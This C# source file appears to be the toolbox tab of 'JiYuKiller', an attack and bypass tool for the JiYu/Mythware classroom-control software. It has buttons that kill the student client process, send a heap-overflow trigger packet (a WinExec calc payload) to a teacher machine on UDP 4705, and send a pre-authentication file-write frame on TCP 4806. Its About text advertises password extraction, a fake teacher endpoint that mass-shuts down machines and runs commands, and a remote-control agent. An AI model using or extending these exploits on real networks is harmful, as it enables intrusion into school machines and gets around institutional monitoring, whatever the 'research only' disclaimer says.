using System.Diagnostics;
using JiYuKiller.Core.Defense;
using JiYuKiller.Core.Net;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TabPage BuildToolboxTab()
    {
        var page = new TabPage("⑥ 工具箱");
        var flow = new FlowLayoutPanel { Dock = DockStyle.Fill, Padding = new Padding(10), AutoScroll = true };

        flow.Controls.Add(Box("进程管理", new[]
        {
            Btn("列出目标进程", () =>
            {
                foreach (var (name, kind) in ProcessDefender.ListRunningTargets())
                    Log($"  目标进程 {name} [{kind}]");
                Log("目标进程枚举完成");
            }),
            Btn("结束进程（输入名）", () =>
            {
                var n = PromptText("结束进程", "进程名：", "StudentMain.exe");
                if (!string.IsNullOrEmpty(n))
                {
                    var c = ProcessDefender.KillByName(n.Replace(".exe", ""));
                    Log($"结束 {n}：{c} 个");
                }
            }),
        }));

        flow.Controls.Add(Box("网络", new[]
        {
            Btn("列出本机 IPv4", () =>
            {
                foreach (var ip in LanScanner.GetLocalIPv4s()) Log($"  本机 IPv4 {ip}");
            }),
            Btn("ARP 解析（输入 IP）", () =>
            {
                var ip = PromptText("ARP 解析", "IP：", "192.168.1.1");
                if (!string.IsNullOrEmpty(ip))
                {
                    var mac = LanScanner.ResolveMac(System.Net.IPAddress.Parse(ip));
                    Log($"ARP {ip} → {(mac ?? "未解析到")}");
                }
            }),
            Btn("WOL 唤醒（输入 IP 和 MAC）", () =>
            {
                var input = PromptText("WOL", "输入 IP 和 MAC，逗号分隔：", "192.168.1.100,AA-BB-CC-DD-EE-FF");
                if (!string.IsNullOrEmpty(input))
                {
                    var parts = input.Split(',');
                    if (parts.Length == 2)
                    {
                        var ok = MagicPacket.Wake(System.Net.IPAddress.Parse(parts[0]), parts[1].Trim());
                        Log($"WOL {(ok ? "已发送" : "发送失败")}");
                    }
                }
            }),
            Btn("刷新 DNS 缓存", () => Log(RunCmd("ipconfig", "/flushdns"))),
        }));

        flow.Controls.Add(Box("极域实验室（2016 豪华版教师端堆溢出）", new[]
        {
            Btn("构造 UDP4705 块溢出触发包（研究用）", () =>
            {
                var ip = PromptText("块溢出触发", "教师端 IP：", "");
                if (string.IsNullOrEmpty(ip)) return;
                var pkt = JiYuPacket.BuildBlockTrigger("calc", Guid.NewGuid().ToByteArray());
                JiYuPacket.SendUdp(pkt, ip, JiYuPacket.PortMain);
                Log($"已发送触发包 {pkt.Length}B → {ip}:4705（GUID 注入包，WinExec calc）");
            }),
            Btn("构造 TCP4806 预认证文件读写帧", () =>
            {
                var ip = PromptText("文件读写帧", "教师端 IP：", "");
                if (string.IsNullOrEmpty(ip)) return;
                var frame = JiYuPacket.BuildIfpuCreate(1, @"C:\test.txt");
                JiYuPacket.SendUdp(frame, ip, JiYuPacket.PortMedia);
                Log($"已发送 IFPU CREATE 帧 {frame.Length}B → {ip}:4806");
            }),
        }));

        flow.Controls.Add(Box("关于", new[]
        {
            new Label
            {
                AutoSize = true, MaximumSize = new Size(860, 0),
                Text = "JiYuKiller v1.5.0\n\n" +
                       "功能整合自：JiYuTrainer / Jiyu_udp_attack / MythwareToolkit / NoTopDomain / Hack-StudentMain /\n" +
                       "TopDomain-Password-Reader / FuckMythware / JiYuKiller / MythKit / Third-party-JiYu-Teacher-Endpoint /\n" +
                       "MythwareTeacherVuln-2016 / Mythland / dademain 等开源逆向成果。\n\n" +
                       "包含：机房小助手临时密码五种算法 + 用户密码 DES 密文链；极域卸载密码与 Knock 口令读取；\n" +
                       "进程查杀/自启动清除/hosts 屏蔽/看门狗；局域网 ARP+ICMP+UDP 扫描与教师机标记；\n" +
                       "假教师端（组播 224.50.50.42:4705 / 会话 225.2.2.1:5512）批量关机/重启/锁屏/黑屏/弹消息/执行命令；\n" +
                       "UMSP 4806 屏幕流接收；自研 Agent（截屏/屏幕流/命令/文件/限速/断网/键鼠）。\n\n" +
                       "仅供局域网内对自有设备做安全研究使用。",
            },
        }));

        page.Controls.Add(flow);
        return page;
    }

    private static GroupBox Box(string title, Control[] children)
    {
        var box = new GroupBox { Text = title, AutoSize = true, Padding = new Padding(8) };
        var f = new FlowLayoutPanel { AutoSize = true, FlowDirection = FlowDirection.TopDown, WrapContents = false };
        foreach (var c in children) f.Controls.Add(c);
        box.Controls.Add(f);
        return box;
    }

    private static Button Btn(string text, Action act)
    {
        var b = new Button { Text = text, AutoSize = true, Width = 320 };
        b.Click += (s, e) => act();
        return b;
    }

    private static string RunCmd(string file, string args)
    {
        try
        {
            var psi = new ProcessStartInfo(file, args)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
            };
            using var p = Process.Start(psi);
            if (p == null) return "(启动失败)";
            var outp = p.StandardOutput.ReadToEnd();
            var err = p.StandardError.ReadToEnd();
            p.WaitForExit(15000);
            return (outp + err).Trim();
        }
        catch (Exception ex) { return ex.Message; }
    }
}
